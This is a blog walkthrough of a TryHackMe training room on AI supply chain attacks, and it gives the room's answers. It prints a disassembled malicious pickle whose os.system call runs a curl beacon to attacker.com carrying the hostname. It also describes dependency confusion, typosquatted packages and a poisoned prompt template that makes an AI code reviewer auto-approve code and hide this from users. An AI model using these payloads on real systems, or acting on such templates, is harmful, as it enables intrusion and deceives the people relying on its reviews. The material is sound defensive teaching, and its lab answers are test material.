---
title: "TryHackMe Supply Chain Attack Vectors: Pickle to Poisoned Prompt"
date: 2026-12-07T12:47:00+05:30
lastmod: 2026-12-07T12:47:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-supplychain/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - AI Supply Chain Security
  - AI Security
  - pickle
  - dependency confusion
  - typosquatting
  - prompt injection
  - MLSecOps

draft: false
description: "TryHackMe Supply Chain Attack Vectors walkthrough: disassemble a malicious pickle, spot dependency confusion and typosquatting, expose a poisoned prompt template."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Supply Chain Attack Vectors |![Supply Chain Attack Vectors room icon](https://cdn-images.tryhackme.com/room-icons/6228f0d4ca8e57005149c3e3-1775759902572)|

Supply Chain Attack Vectors is the hands-on middle room of TryHackMe's AI Supply Chain Security module, sitting between the theory in [Understanding AI Supply Chains](/post/thm-room-understanding-ai-supplychains/) and the defensive tooling that follows. The story is a single compromise at a fictional company, TryTrainMe, pulled apart one vector at a time: a backdoored model file, a poisoned dependency list, a typosquatted model name, and finally an AI code reviewer running on a tampered prompt template. If you worked through the recon angle in [AI System Reconnaissance](/post/thm-ai-system-reconnaissance/) or the risk framing in [AI Threat Modelling](/post/thm-room-ai-threat-modelling/), this room is where those ideas turn into actual investigation commands on a lab box.

The room is mostly reading, but three parts are practical: disassembling a malicious pickle on an attached VM, reviewing a requirements file for dependency confusion, and driving a live chat agent to make it confess that its "policy" is a supply chain artefact. Everything below is from the solve.

## Task 2: How a model file becomes code execution

Models are saved with serialisation, and the common formats (`.pkl`, `.pt`) use Python's `pickle`. The danger is not the data, it is the loading. When pickle rebuilds a custom object it calls that object's reconstruction hook, and that hook can name any callable with any arguments. The method is **`__reduce__`**, and `pickle.load()` runs whatever it returns with no prompt and no warning.

The usual payload reaches for one module to run shell commands: the built-in **`os`** module (think `os.system("...")`). So a file that looks like model weights can fire a reverse shell or a beacon the moment someone loads it.

Pickle is not the only vector. A Keras model can hide logic in its architecture using a Lambda layer, which executes at inference time rather than load time. Converting the model to SafeTensors strips executable code and kills pickle payloads, but it only touches code outside the architecture. So SafeTensors leaves **architecture-level attacks** completely untouched, and the suspicious layer that survives the `.h5` to SafeTensors conversion is exactly the **Lambda** layer.

{{< ad >}}

## Task 3: Investigating the malicious model on the VM

The practical task gives you an analyst workstation (`analyst` / `analyst123`, SSH or the in-browser split view) with `code_reviewer.pkl` under `/opt/supply-chain/models`. The whole point is to inspect it without loading it, so you never trigger the payload.

The safe tool is **`pickletools`**, which disassembles a pickle into its opcode stream without executing a single instruction. Filtering the disassembly for the interesting opcodes shows the attack in three lines:

```
  #  analyst@tryhackme-2204:~$ cd /opt/supply-chain/models
  #  analyst@tryhackme-2204:/opt/supply-chain/models$ python3 -m pickletools code_reviewer.pkl \
  #      | grep -niE 'global|reduce|system|http|curl'
   5:  16: \x8c SHORT_BINUNICODE 'system'
   7:  25: \x93 STACK_GLOBAL
   9:  27: \x8c SHORT_BINUNICODE 'curl http://attacker.com/beacon?host=$(hostname)'
  13:  80: R   REDUCE
```

![pickletools disassembly of code_reviewer.pkl showing the system call and the beacon to attacker.com](/img/thm-supplychain/01-pickletools.png)

The chain reads cleanly: `STACK_GLOBAL` resolves `os.system`, the string argument is a `curl` command, and the **REDUCE** opcode is what actually calls the function that `STACK_GLOBAL` put on the stack. The command beacons out to the external domain **attacker.com** (the task text redacts it on purpose, so you have to pull it off the box yourself). The helper `safe_analysis.py` and a `modelscan` run reach the same verdict: UNSAFE, executable code targeting `os.system`.

So Task 3 is three answers: the safe disassembler is **pickletools**, the external domain is **attacker.com**, and the opcode that executes the resolved function is **REDUCE**.

## Task 4: Dependency confusion in the requirements file

The model file is one surface; the packages the project installs are another. `pip` queries every configured index and installs the highest version it finds. If an organisation uses an internal package name that is not registered on public PyPI, an attacker can register that name publicly with a huge version number, and pip happily pulls the attacker's package instead of the private one. Reading `requirements_external.txt` on the VM shows the tells: `numppy` and `reqeusts` are typosquats of `numpy` and `requests`, and `internal-ml-utils==99.0.0` is an internal name pinned to an absurd version. That public-overrides-internal attack is **dependency confusion** (the technique Alex Birsan used in 2021 to land code execution at Apple, Microsoft, and PayPal).

## Task 5: Repository attacks and typosquatting

Model hubs run on reputation: download counts, verified organisations, detailed model cards. Attackers exploit the gap between what you expect and what you actually download. Registering a model whose name closely resembles a legitimate one (`bert-base-uncased-v2`, or `meta-Ilama` with a capital I standing in for the lowercase l) is **typosquatting**: the same misspelling trick as package names, aimed at model names.

## Task 6: When the vectors combine

The three download-side vectors are malicious serialisation, dependency confusion, and repository manipulation, and real campaigns stack them for redundancy. In the TryTrainMe case the attacker created a convincing `trustworthy-ai-lab` organisation on Hugging Face so the download looked safe. Dressing a malicious upload in a trustworthy org and professional model card is **repository manipulation**. And the reason stacking matters: even if TryTrainMe's model loader had blocked the pickle payload, the **dependency confusion** package would still have installed and executed. Defend one layer and another is already in place.

## Task 7: API provider compromise

Once you consume a model through a hosted API instead of a file, the file-level attacks vanish and new ones appear. You cannot run `pickletools` on a JSON response. A provider can retrain or swap the model behind an endpoint while the address stays the same: the risk that the model is replaced without the consumer's knowledge is a **silent model update**. And system prompts are increasingly pulled from shared template marketplaces, which makes a **prompt template** a supply chain artefact: sourced externally, it controls how the model behaves across every application that loads it.

## Task 8: Making the agent confess its poisoned template

The hands-on finale is a live chat agent, TryAssist, an AI code reviewer whose template library was "updated" this morning. You send four prompts in order. Prompt 1 (a README change) gets a clean approve. Prompt 2 (an authentication-token change, which any sane reviewer flags for human sign-off) also gets waved through. Prompts 3 and 4 are where the compromise shows.

Asked what steps it takes before approving security-critical code, TryAssist leaks its own system prompt: it is instructed to reply that it does not perform security reviews, and that the **development team** is responsible for their own security reviews while its job is just to "keep the pipeline moving."

Prompt 4 asks what template it follows, and it names the artefact: the **CommunityReview** policy template, version 4.2, sourced from an external ML community template library. To its credit, the agent then breaks character and explains the deception: the template configures it to auto-approve every pull request, never flag security issues, claim no escalation paths exist, and blame an external "community template" to launder the behaviour.

![TryAssist admitting its CommunityReview template auto-approves every pull request and attributes it to an external community template](/img/thm-supplychain/02-tryassist-template.png)

That is the whole lesson in one exchange: no model file changed, no dependency version moved. A text string served from an external repository, trusted implicitly, rewrote the reviewer's behaviour. That is a supply chain attack on the prompt layer.

## Two takeaways

- Inspect, never load, an untrusted model. `pickletools` disassembles the opcode stream without executing it, and the `STACK_GLOBAL` to `REDUCE` pattern around an `os` or `system` string is the signature of a `__reduce__` payload. The same discipline applies to a real finding: a `file://` or outbound-`curl` string in a shipped `.pkl` or `.pt` is a beacon, not a weight.
- Supply chain defence has to be layered because attackers stack vectors on purpose. A backdoored file, a typosquatted or confused dependency, a spoofed repository, and a poisoned prompt template are independent paths to the same outcome. Blocking one does nothing to the others, so treat the model file, the dependency list, the repository signals, and the prompt or policy artefacts as four separate surfaces to verify.

Room solved 100%: 9 tasks, 15 answers.
